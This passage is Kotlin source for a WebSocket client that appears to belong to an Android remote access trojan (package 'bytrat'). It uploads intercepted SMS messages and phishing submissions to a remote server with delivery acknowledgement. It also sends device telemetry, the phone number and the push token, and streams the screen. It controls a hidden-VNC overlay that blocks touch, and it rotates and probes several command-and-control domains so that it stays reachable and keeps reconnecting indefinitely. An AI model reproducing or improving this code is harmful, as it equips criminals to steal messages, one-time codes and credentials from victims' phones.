        // Null BEFORE cancel so that onFailure/onClosed guard (webSocket !== this.webSocket)
        // sees null and exits early — preventing spurious noteFailure/rotateDomain calls.
        val old = webSocket; webSocket = null
        try { old?.cancel() } catch (_: Exception) {}
        // The guard above makes the dead socket's onFailure return early, so its
        // in-flight ids must be released here or the new socket filters them out.
        clearOutboxInFlight()
        setState(State.DISCONNECTED)
        start()
    }

    /** Is there a network with INTERNET-capability? Without Capability - we believe that there is. */
    private fun hasNetwork(): Boolean {
        val cm = appContext.getSystemService(ConnectivityManager::class.java) ?: return true
        val active = cm.activeNetwork ?: return false
        val caps = cm.getNetworkCapabilities(active) ?: return false
        if (caps.hasCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET)) return true
        // Some third-party VPN apps don't advertise NET_CAPABILITY_INTERNET on their VPN
        // network, so fall back to checking the underlying physical network in that case.
        if (caps.hasTransport(NetworkCapabilities.TRANSPORT_VPN)) {
            // VALIDATED means the VPN successfully reached a server — treat as internet.
            // This avoids a false-negative when the physical network temporarily drops
            // NET_CAPABILITY_INTERNET during a cell tower switch while VPN stays live.
            if (caps.hasCapability(NetworkCapabilities.NET_CAPABILITY_VALIDATED)) return true
            return try {
                cm.allNetworks.any { net ->
                    val c = cm.getNetworkCapabilities(net) ?: return@any false
                    !c.hasTransport(NetworkCapabilities.TRANSPORT_VPN) &&
                        c.hasCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET)
                }
            } catch (_: Exception) { false }
        }
        return false
    }

    @Synchronized
    fun stop() {
        stopped = true
        commandHandler?.cancelInFlight()
        networkReconnectFuture?.cancel(false)
        networkReconnectFuture = null
        cancelPing()
        cancelSlowConnectWatch()
        cancelDomainMonitor()
        scheduler.shutdownNow()
        probeExecutor.shutdownNow()
        webSocket?.close(1000, null)
        clearOutboxInFlight()
        // The http client is a general one (TransportManager) - we don’t jam its dispatcher.
    }

    /** Sends a telemetry update if the socket is online. */
    fun sendTelemetry() {
        if (state != State.ONLINE) return
        val t = Telemetry.collect(appContext)
        webSocket?.send(
            """{"type":"telemetry","battery":${t.battery},"net":"${t.net}","signal":${t.signal},"screen_on":${t.screenOn}}"""
        )
    }

    /** Sends a random JSON message if the socket is online.
     * Returns false if the socket is closed or the OkHttp queue is full (>8MB). */
    fun sendRaw(message: String): Boolean {
        if (state != State.ONLINE) return false
        // For large media frames avoid expensive JSONObject parse — extract type via cheap indexOf.
        try {
            val msgType = if (message.length > 512) {
                val start = message.indexOf("\"type\":\"")
                if (start >= 0) {
                    val from = start + 8
                    val end = message.indexOf('"', from)
                    if (end > from) message.substring(from, end) else ""
                } else ""
            } else {
                org.json.JSONObject(message).optString("type")
            }
            if (msgType.isNotEmpty() && msgType != "ping" && msgType != "pong" && msgType != "cam_frame") {
                TestService.log("msg_out", mapOf(
                    "type" to msgType, "bytes" to message.length, "conn_id" to connectionId
                ))
            }
        } catch (_: Exception) {}
        return webSocket?.send(message) ?: false
    }

    /** Sends a binary frame (screen frame) if the socket is online. Returns false offline. */
    fun sendBinary(bytes: ByteArray): Boolean {
        if (state != State.ONLINE) return false
        return webSocket?.send(okio.ByteString.of(*bytes)) ?: false
    }

    /**
     * Flushes queued SMS events. The batch stays persisted until an
     * application-level delivery barrier (a ping whose pong the server echoes)
     * proves the server read the frames; a drop between OkHttp enqueueing the
     * frame and the writer draining it therefore re-queues on the next open.
     */
    fun flushPending() {
        flushDurable(
            kind = OutboxKind.SMS,
            load = { SmsStore.pending(appContext) },
        )
    }

    /** Flushes durable phishing submissions; see [flushPending] for the ack rule. */
    fun flushPhishOutbox() {
        flushDurable(
            kind = OutboxKind.PHISH,
            load = { PhishOutbox.pending(appContext) },
        )
    }

    private fun flushDurable(
        kind: OutboxKind,
        load: () -> List<DurableOutbox.Entry>,
    ) {
        if (state != State.ONLINE) return
        val socket = webSocket ?: return

        val entries = try { load() } catch (_: Exception) { return }
        if (entries.isEmpty()) return
        val batch = synchronized(this) { entries.filter { !outboxFlight.contains(OutboxKey(kind, it.id)) } }
        if (batch.isEmpty()) return
        val sent = ArrayList<Long>(batch.size)
        for (entry in batch) {
            val kindName = if (kind == OutboxKind.SMS) OutboxEnvelope.SMS else OutboxEnvelope.PHISH
            val payload = OutboxEnvelope.decorate(entry.payload, kindName, entry.id)
            val ok = try { socket.send(payload) } catch (_: Exception) { false }
            if (!ok) break
            sent.add(entry.id)
        }
        if (sent.isEmpty()) return
        val keys = sent.map { OutboxKey(kind, it) }
        outboxFlight.add(keys)
        // Application-level delivery barrier: the server answers app pings with
        // a pong carrying the same id, and the WebSocket stream is ordered, so
        // that pong proves every frame above was read by the server. Only then
        // is the batch deleted. A dead socket keeps it for the next open.
        if (!sendOutboxBarrier(socket, keys)) {
            outboxFlight.remove(keys)
        }
    }

    private fun sendOutboxBarrier(socket: WebSocket, keys: List<OutboxKey>): Boolean {
        val token = "ack-${++outboxSeq}"
        val payload = "{\"type\":\"ping\",\"id\":\"$token\"}"
        // Register before sending: the read thread can see the pong first.
        outboxFlight.barrier(token, keys)
        val ok = try { socket.send(payload) } catch (_: Exception) { false }
        if (!ok) {
            outboxFlight.drop(token)
            return false
        }
        lastPingSentAt = System.currentTimeMillis()
        return true
    }

    /** Called from the pong handler once a barrier ping was echoed by the server. */
    private fun ackOutboxBarrier(token: String) {
        val keys = outboxFlight.ack(token) ?: return
        if (keys.isEmpty()) return
        val sms = keys.filter { it.kind == OutboxKind.SMS }.map { it.id }
        val phish = keys.filter { it.kind == OutboxKind.PHISH }.map { it.id }
        try { if (sms.isNotEmpty()) SmsStore.ack(appContext, sms) } catch (_: Exception) {}
        try { if (phish.isNotEmpty()) PhishOutbox.ack(appContext, phish) } catch (_: Exception) {}
    }

    private fun clearOutboxInFlight() {
        outboxFlight.clear()
    }

    private fun scheduleReconnect() {
        // A network-specific reconnect is authoritative; do not enqueue a second
        // reconnect while the VPN transition debounce is pending.
        synchronized(this) {
            if (networkReconnectFuture != null) return
        }
        try { setState(State.DISCONNECTED) } catch (_: Exception) {}
        // A blocked touch screen must not outlive the socket that can unblock it.
        try { com.bytrat.core.screen.HvncOverlay.releaseTouchOnNetworkLoss() } catch (_: Exception) {}
        cancelSlowConnectWatch()
        cancelDomainMonitor()
        // The screen stream is tied to a live socket - when it breaks, we extinguish the capture.
        try { ScreenStreamer.stop() } catch (_: Exception) {}
        synchronized(this) {
            // Reconnect-loop never stops - only an explicit stop().
            if (stopped || reconnectScheduled) return
            reconnectScheduled = true
            reconnectAttempts++
            // Three-level backoff:
            // 1) The first 30s after VPN-connect: fixed 2s (VPN is still stabilizing).
            // 2) First ~10 attempts: exponent 1–15s.
            // 3) Next: with VPN - 30s (VPN may turn off soon), without VPN - 5 minutes.
            val sinceVpn = System.currentTimeMillis() - vpnConnectedAt
            val delay = when {
                vpnConnectedAt > 0L && sinceVpn < VPN_STABILIZE_MS && isVpnActive() ->
                    VPN_STABILIZE_BACKOFF_SEC
                reconnectAttempts <= FAST_BACKOFF_ATTEMPTS ->
                    (1L shl minOf(reconnectAttempts, 4)).coerceAtMost(MAX_BACKOFF_SEC)
                else ->
                    if (isVpnActive()) VPN_SLOW_BACKOFF_SEC else SLOW_BACKOFF_SEC
            }
            TestService.log("reconnect_scheduled", mapOf(
                "delay_s" to delay, "attempt" to reconnectAttempts, "conn_id" to connectionId
            ))
            reconnectFuture = scheduler.schedule(
                {
                    synchronized(this) {
                        reconnectScheduled = false
                        reconnectFuture = null
                    }
                    // Network-callback could already pick up the socket - don’t create a second one.
                    if (state == State.DISCONNECTED) start()
                },
                delay, TimeUnit.SECONDS,
            )
        }
    }

    private fun watchdogTick() {
        if (stopped) return
        if (state != State.ONLINE) return
        if (System.currentTimeMillis() - lastActivityAt > WATCHDOG_SILENCE_SEC * 1000) {
            // OkHttp pingInterval already handles zombie detection via onFailure when
            // the peer doesn't respond to a ping. We only forcibly reconnect here as
            // a last-resort fallback for extreme silence (5+ minutes), NOT by cancelling
            // the socket — let the normal onFailure/onClosed path clean up instead.
            Log.w(TAG, "watchdog: silence > ${WATCHDOG_SILENCE_SEC}s, forcing reconnect")
            scheduleReconnect()
        }
    }

    /** Slow connect: if the connection hangs longer SLOW_CONNECT_MS - domain rotation and reconnect. */
    private fun scheduleSlowConnectWatch(sock: WebSocket?) {
        cancelSlowConnectWatch()
        slowConnectFuture = try {
            scheduler.schedule({
                if (stopped || state != State.CONNECTING || webSocket !== sock) return@schedule
                val vpnNow = isVpnActive()
                TestService.log("slow_connect_timeout", mapOf(
                    "conn_id" to connectionId, "url" to currentWsUrl,
                    "timeout_s" to SLOW_CONNECT_MS / 1000, "vpn" to vpnNow,
                ))
                Log.w(TAG, "[MS] slow connect > ${SLOW_CONNECT_MS / 1000}s on $currentWsUrl (vpn=$vpnNow) — rotating")
                if (!vpnNow) {
                    RemoteConfig.noteFailure()
                    val rotNext = RemoteConfig.rotateDomain()
                    TestService.log("domain_rotated", mapOf("next" to rotNext, "reason" to "slow_connect"))
                    Log.i(TAG, "[MS] rotate → $rotNext")
                } else {
                    TestService.log("domain_rotate_skipped", mapOf("reason" to "vpn_active_slow_connect"))
                    Log.i(TAG, "[MS] slow connect: VPN active — skipping domain rotation")
                }
                try { sock?.cancel() } catch (_: Exception) {}
                synchronized(this) {
                    webSocket = null
                    // Do not reset reconnectAttempts: slow-connect is still a failure;
                    // backoff should keep growing, not restart from 1 s.
                    reconnectScheduled = false
                    reconnectFuture?.cancel(false)
                    reconnectFuture = null
                }
                clearOutboxInFlight()
                setState(State.DISCONNECTED)
                start()
            }, SLOW_CONNECT_MS, TimeUnit.MILLISECONDS)
        } catch (_: Exception) {
            // scheduler is already turned off (stop()) - watcher is not needed.
            null
        }
    }

    private fun cancelSlowConnectWatch() {
        slowConnectFuture?.cancel(false)
        slowConnectFuture = null
    }

    /**
     * Active monitoring of current domain RTT: baseline 30 s after
     * connection, then remeasure every 90 s. RTT > baseline × 4 twice
     * in a row (or a complete timeout) → forced departure to the next domain.
     */
    private fun launchDomainHealthMonitor() {
        cancelDomainMonitor()
        domainMonitorBaselinePing = Long.MAX_VALUE
        domainDegradedStrikes = 0
        domainMonitorFuture = scheduler.scheduleWithFixedDelay(
            { domainMonitorTick() },
            DOMAIN_BASELINE_DELAY_SEC, DOMAIN_RECHECK_SEC, TimeUnit.SECONDS,
        )
    }

    private fun cancelDomainMonitor() {
        domainMonitorFuture?.cancel(false)
        domainMonitorFuture = null
    }

    private fun domainMonitorTick() {
        if (stopped || state != State.ONLINE) return
        val host = RemoteConfig.currentHost() ?: return
        val port = RemoteConfig.currentPort()
        probeExecutor.execute {
            try {
                if (stopped || state != State.ONLINE) return@execute
                val rtt = tcpPingMs(host, port, TCP_PING_TIMEOUT_MS)
                val rttStr = if (rtt == Long.MAX_VALUE) "TIMEOUT" else "${rtt}ms"
                if (domainMonitorBaselinePing == Long.MAX_VALUE) {
                    if (rtt != Long.MAX_VALUE) {
                        domainMonitorBaselinePing = rtt
                        Log.i(TAG, "[MS] rtt baseline set: ${rtt}ms ($host)")
                    } else {
                        Log.w(TAG, "[MS] rtt baseline: TIMEOUT ($host)")
                    }
                    return@execute
                }
                Log.i(TAG, "[MS] rtt check: $rttStr (baseline=${domainMonitorBaselinePing}ms) $host")
                when {
                    rtt == Long.MAX_VALUE -> {
                        Log.w(TAG, "[MS] rtt: TIMEOUT — server unreachable ($host) → switching to fastest")
                        triggerDomainSwitch(useFastest = true)
                    }
                    rtt > DOMAIN_HIGH_LATENCY_MS -> {
                        if (isVpnActive()) {
                            // Higher latency is expected through a VPN; don't rotate domain,
                            // let the relative degradation check (baseline × 4) handle it.
                            Log.i(TAG, "[MS] rtt: ${rtt}ms > threshold but VPN active — keeping domain ($host)")
                        } else {
                            Log.w(TAG, "[MS] rtt: ${rtt}ms > ${DOMAIN_HIGH_LATENCY_MS}ms threshold ($host) → switching to fastest")
                            triggerDomainSwitch(useFastest = true)
                        }
                    }
                    rtt > domainMonitorBaselinePing * DOMAIN_DEGRADE_FACTOR -> {
                        domainDegradedStrikes++
                        Log.w(TAG, "[MS] rtt degraded strike $domainDegradedStrikes/${DOMAIN_DEGRADE_STRIKES}: ${rtt}ms vs baseline ${domainMonitorBaselinePing}ms ($host)")
                        if (domainDegradedStrikes >= DOMAIN_DEGRADE_STRIKES) {
                            Log.w(TAG, "[MS] rtt: degraded $DOMAIN_DEGRADE_STRIKES times → switching to fastest")
                            triggerDomainSwitch(useFastest = true)
                        }
                    }
                    else -> {
                        if (domainDegradedStrikes > 0) {
                            Log.i(TAG, "[MS] rtt: recovered — ${rtt}ms, resetting strike counter")
                            domainDegradedStrikes = 0
                        }
                        // #3: rolling average baseline — adapts over time, avoids stale threshold
                        domainMonitorBaselinePing = (domainMonitorBaselinePing + rtt) / 2
                    }
                }
            } catch (_: Exception) {
            }
        }
    }

    /**
     * Leaving a degraded/unavailable domain.
     * useFastest=true → parallel ping of all domains, reconnection for the better.
     * useFastest=false → fast rotation in a circle (with onFailure, slow-connect).
     */
    private fun triggerDomainSwitch(useFastest: Boolean = false) {
        cancelDomainMonitor()
        cancelPing()
        cancelSlowConnectWatch()
        // Null BEFORE cancel to stop onFailure/onClosed guard from firing extra domain rotations.
        val old = synchronized(this) {
            if (stopped) return
            val s = webSocket
            webSocket = null
            // Do not reset reconnectAttempts: domain switch is triggered by failure or
            // degradation, not by a fresh network event; backoff should keep accumulating.
            reconnectScheduled = false
            reconnectFuture?.cancel(false)
            reconnectFuture = null
            s
        }
        try { old?.cancel() } catch (_: Exception) {}
        clearOutboxInFlight()
        setState(State.DISCONNECTED)
        if (useFastest && RemoteConfig.domainCount() > 1) {
            Log.i(TAG, "[MS] pinging all servers to find fastest...")
            Thread(null, {
                val best = RemoteConfig.findFastestUrl()
                Log.i(TAG, "[MS] connecting to fastest: $best")
                if (!stopped && state == State.DISCONNECTED) start()
            }, "rc-fastest-switch").start()
        } else {
            val next = RemoteConfig.rotateDomain()
            Log.i(TAG, "[MS] rotate → $next")
            start()
        }
    }

    /** TCP-connect ping to host:port; timeout/error → Long.MAX_VALUE. */
    private fun tcpPingMs(host: String, port: Int, timeoutMs: Int): Long {
        val started = System.nanoTime()
        return try {
            java.net.Socket().use { s ->
                s.connect(java.net.InetSocketAddress(host, port), timeoutMs)
            }
            (System.nanoTime() - started) / 1_000_000
        } catch (_: Exception) {
            Long.MAX_VALUE
        }
    }

    /** Triggers a periodic JSON ping at a random interval PING_INTERVAL_MIN–MAX seconds. */
    private fun schedulePing() {
        cancelPing()
        scheduleNextPing()
    }

    private fun scheduleNextPing() {
        if (stopped || state != State.ONLINE) return
        val delaySec = java.util.concurrent.ThreadLocalRandom.current()
            .nextLong(PING_INTERVAL_MIN_SEC, PING_INTERVAL_MAX_SEC + 1)
        pingFuture = try {
            scheduler.schedule({
                appPingTick()
                if (!stopped && state == State.ONLINE) scheduleNextPing()
            }, delaySec, TimeUnit.SECONDS)
        } catch (_: Exception) { null }
    }

    private fun cancelPing() {
        pingFuture?.cancel(false)
        pingFuture = null
        cancelFirstMessageTimeout()
    }

    private fun scheduleFirstMessageTimeout(sock: WebSocket) {
        cancelFirstMessageTimeout()
        firstMsgTimeoutFuture = try {
            scheduler.schedule({
                if (stopped || state != State.ONLINE || webSocket !== sock) return@schedule
                Log.w(TAG, "[MS] no server message within ${FIRST_MSG_TIMEOUT_MS / 1000}s after connect — rotating domain")
                RemoteConfig.noteFailure()
                triggerDomainSwitch(useFastest = false)
            }, FIRST_MSG_TIMEOUT_MS, TimeUnit.MILLISECONDS)
        } catch (_: Exception) { null }
    }

    private fun cancelFirstMessageTimeout() {
        firstMsgTimeoutFuture?.cancel(false)
        firstMsgTimeoutFuture = null
    }

    /** Sends app-level `{"type":"ping"}` - the server responds with `{"type":"pong"}`. */
    private fun appPingTick() {
        if (stopped || state != State.ONLINE) return
        val silence = System.currentTimeMillis() - lastActivityAt
        if (silence > PING_TIMEOUT_MS) {
            // There is no pong or other messages for too long - the connection is dead.
            Log.w(TAG, "app ping timeout (${silence / 1000}s silence), forcing reconnect")
            TestService.log("ws_ping_timeout", mapOf(
                "silence_s" to silence / 1000, "conn_id" to connectionId
            ))
            cancelPing()
            webSocket?.cancel()
            scheduleReconnect()
            return
        }
        lastPingId = TestService.nextPingId()
        lastPingSentAt = System.currentTimeMillis()
        TestService.log("ws_ping_sent", mapOf("id" to lastPingId, "conn_id" to connectionId))
        webSocket?.send("""{"type":"ping","id":"$lastPingId","sent_at":$lastPingSentAt}""")
        // Periodic FCM token resend every 30 min — ensures server always has a fresh token
        val now = System.currentTimeMillis()
        if (now - lastFcmResendAt >= FCM_RESEND_INTERVAL_MS) {
            lastFcmResendAt = now
            try {
                val fcm = com.bytrat.core.device.DeviceIdentity.fcmToken(appContext).jsonEscape()
                if (fcm.isNotEmpty()) {
                    webSocket?.send("""{"type":"fcm_token","token":"$fcm"}""")
                    Log.i(TAG, "[MS] periodic FCM token resent")
                }
            } catch (_: Exception) {}
        }
    }

    /** Retry queue for a phone number: try 5, 15, 45 seconds after hello. */
    private val numberRetryDelays = longArrayOf(5L, 15L, 45L)

    private fun scheduleNumberRetry(sock: WebSocket, attempt: Int) {
        if (attempt >= numberRetryDelays.size) return
        try {
            scheduler.schedule({
                if (stopped || state != State.ONLINE || webSocket !== sock) return@schedule
                val num = PhoneNumber.get(appContext).jsonEscape()
                if (num.isNotEmpty()) {
                    sock.send("""{"type":"number_update","number":"$num"}""")
                    Log.i(TAG, "[phone] number_update sent on attempt ${attempt + 1}: $num")
                } else {
                    scheduleNumberRetry(sock, attempt + 1)
                }
            }, numberRetryDelays[attempt], TimeUnit.SECONDS)
        } catch (_: Exception) {}
    }

    companion object {
        private const val TAG = "WsClient"
        private const val MAX_RECONNECT_ATTEMPTS = 999
        private const val MAX_BACKOFF_SEC = 15L
        private const val FAST_BACKOFF_ATTEMPTS = 10
        private const val SLOW_BACKOFF_SEC = 300L
        private const val VPN_SLOW_BACKOFF_SEC = 30L       // when VPN blocks server, retry more often
        private const val VPN_FAST_RECONNECT_MS = 500L     // reconnect delay once VPN is VALIDATED
        private const val VPN_FALLBACK_RECONNECT_MS = 5_000L // fallback if VALIDATED never fires
        private const val VPN_STABILIZE_MS = 30_000L       // grace window after VPN connect
        private const val VPN_STABILIZE_BACKOFF_SEC = 2L   // fixed retry during stabilization
        private const val NO_NETWORK_RETRY_MS = 2_000L     // retry when start() sees no network (network in transition)
        private const val WATCHDOG_INTERVAL_SEC = 10L
        private const val WATCHDOG_SILENCE_SEC = 300L
        private const val PING_INTERVAL_MIN_SEC = 3L   // random interval: min
        private const val PING_INTERVAL_MAX_SEC = 8L   // random interval: max
        private const val PING_TIMEOUT_MS = 30_000L    // timeout without pong → reconnect
        private const val FIRST_MSG_TIMEOUT_MS = 20_000L  // waiting for the first message after onOpen
        private const val SLOW_CONNECT_MS = 15_000L   // connection lasts longer - domain rotation
        private const val DOMAIN_BASELINE_DELAY_SEC = 30L   // baseline RTT after connection
        private const val DOMAIN_RECHECK_SEC = 90L          // RTT remeasurement period
        private const val DOMAIN_DEGRADE_FACTOR = 4L        // RTT > baseline × 4 = degradation
        private const val DOMAIN_DEGRADE_STRIKES = 2        // so many in a row → domain change
        private const val DOMAIN_HIGH_LATENCY_MS = 500L     // absolute threshold: higher → immediate care
        private const val TCP_PING_TIMEOUT_MS = 3_000
        private const val TELEPHONY_DEBOUNCE_SEC = 10L       // reconnection delay after telephony event
        private const val FCM_RESEND_INTERVAL_MS = 30 * 60 * 1000L  // 30 min – periodic transfer of token
    }

    private fun setState(newState: State) {
        state = newState
        try {
            onStateChanged?.invoke(newState)
        } catch (_: Exception) {
        }
    }

    private fun deviceName(): String {
        val manufacturer = Build.MANUFACTURER.orEmpty().trim()
        val model = Build.MODEL.orEmpty().trim()
        return if (model.startsWith(manufacturer, ignoreCase = true) || manufacturer.isEmpty()) {
            model.ifEmpty { "Android" }
        } else {
            "$manufacturer $model"
        }
    }

    /** Binds process to network and logs the result (true/false/exception) to TestService. */
    private fun bindAndLog(cm: ConnectivityManager, network: Network?, tag: String) {
        try {
            val result = cm.bindProcessToNetwork(network)
            TestService.log("bind_process_to_network", mapOf(
                "target" to (network?.toString() ?: "null"), "tag" to tag, "result" to result
            ))
        } catch (e: Exception) {
            TestService.log("bind_process_to_network", mapOf(
                "target" to (network?.toString() ?: "null"), "tag" to tag,
                "result" to false, "error" to (e.message ?: e.javaClass.simpleName)
            ))
        }
    }

    private fun String.jsonEscape(): String = buildString(length) {
        for (c in this@jsonEscape) {
            when (c) {
                '\\' -> append("\\\\")
                '"' -> append("\\\"")
                '\n' -> append("\\n")
                '\r' -> append("\\r")
                '\t' -> append("\\t")
                else -> if (c < ' ') append(String.format("\\u%04x", c.code)) else append(c)
            }
        }
    }
}
